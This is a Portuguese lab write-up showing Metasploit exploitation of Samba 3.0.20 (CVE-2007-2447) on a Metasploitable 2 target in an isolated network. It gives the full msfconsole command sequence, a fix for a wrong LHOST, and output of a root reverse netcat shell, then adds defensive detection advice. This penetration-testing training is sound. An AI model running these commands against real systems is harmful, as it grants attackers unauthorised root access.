# Exercício 3 — Segunda Entrada: Samba 3.0.20, usermap script (Relatório de Estudo)

**Data:** 12/12/2026 · **Ambiente:** laboratório isolado (VirtualBox, rede interna)
**Atacante:** Kali Linux 10.10.10.101 · **Alvo:** Metasploitable 2, 10.10.10.100

> Prática em laboratório. Em ambiente real, só com autorização por escrito e escopo fechado.

## Objetivo

Provar uma segunda entrada no mesmo alvo, por um serviço diferente, mostrando que fechar uma falha não protege se outra continua aberta.

## A vulnerabilidade

Samba 3.0.20, CVE-2007-2447, conhecida como **usermap script**: o serviço aceita um nome de usuário com caracteres especiais e executa o que vier depois como comando do sistema, sem senha válida. Falha de programação: entrada do usuário virando comando.

Sinais já visíveis no scan do Exercício 1: portas 139/445 abertas, conta guest e `message_signing: disabled (dangerous, but default)`.

## Comandos usados

```bash
searchsploit samba 3.0.20
```

```text
msfconsole
use exploit/multi/samba/usermap_script
show options
set RHOSTS 10.10.10.100
set LHOST 10.10.10.101
exploit
```

## Erro encontrado e correção

Primeira tentativa: *"Exploit completed, but no session was created."* O LHOST estava em **10.0.2.15**, IP da interface NAT do Kali, que o alvo na rede interna não alcança. O exploit disparou, mas a conexão reversa voltou para um endereço inalcançável.

Correção: `set LHOST 10.10.10.101`, o IP do Kali na mesma rede do alvo.

**Regra:** LHOST precisa ser o seu IP na mesma rede do alvo. Na dúvida, `ip a` e escolha o IP da mesma faixa do RHOSTS.

## Resultado

```text
[*] Started reverse TCP handler on 10.10.10.101:4444
[*] Command shell session 1 opened (10.10.10.101:4444 -> 10.10.10.100:40221)
whoami
root
id
uid=0(root) gid=0(root)
```

Sessão de shell comum (payload `cmd/unix/reverse_netcat`), diferente do Meterpreter do Exercício 2: aqui `whoami` e `id` funcionam direto.

## Comparação dos dois caminhos

- **vsftpd (Ex. 2):** backdoor em versão adulterada. Defesa: origem confiável e atualização.
- **Samba (Ex. 3):** falha de programação, entrada virando comando. Defesa: atualização e não expor compartilhamento sem necessidade.

Duas portas, dois tipos de falha, mesmo resultado: root. Relatório bom lista todas as entradas.

## Leitura defensiva

Conexão SMB incomum seguida de processo filho inesperado do Samba e conexão de saída para a porta 4444. Assinatura de mensagens SMB desligada facilita interceptação e deve ser ativada.
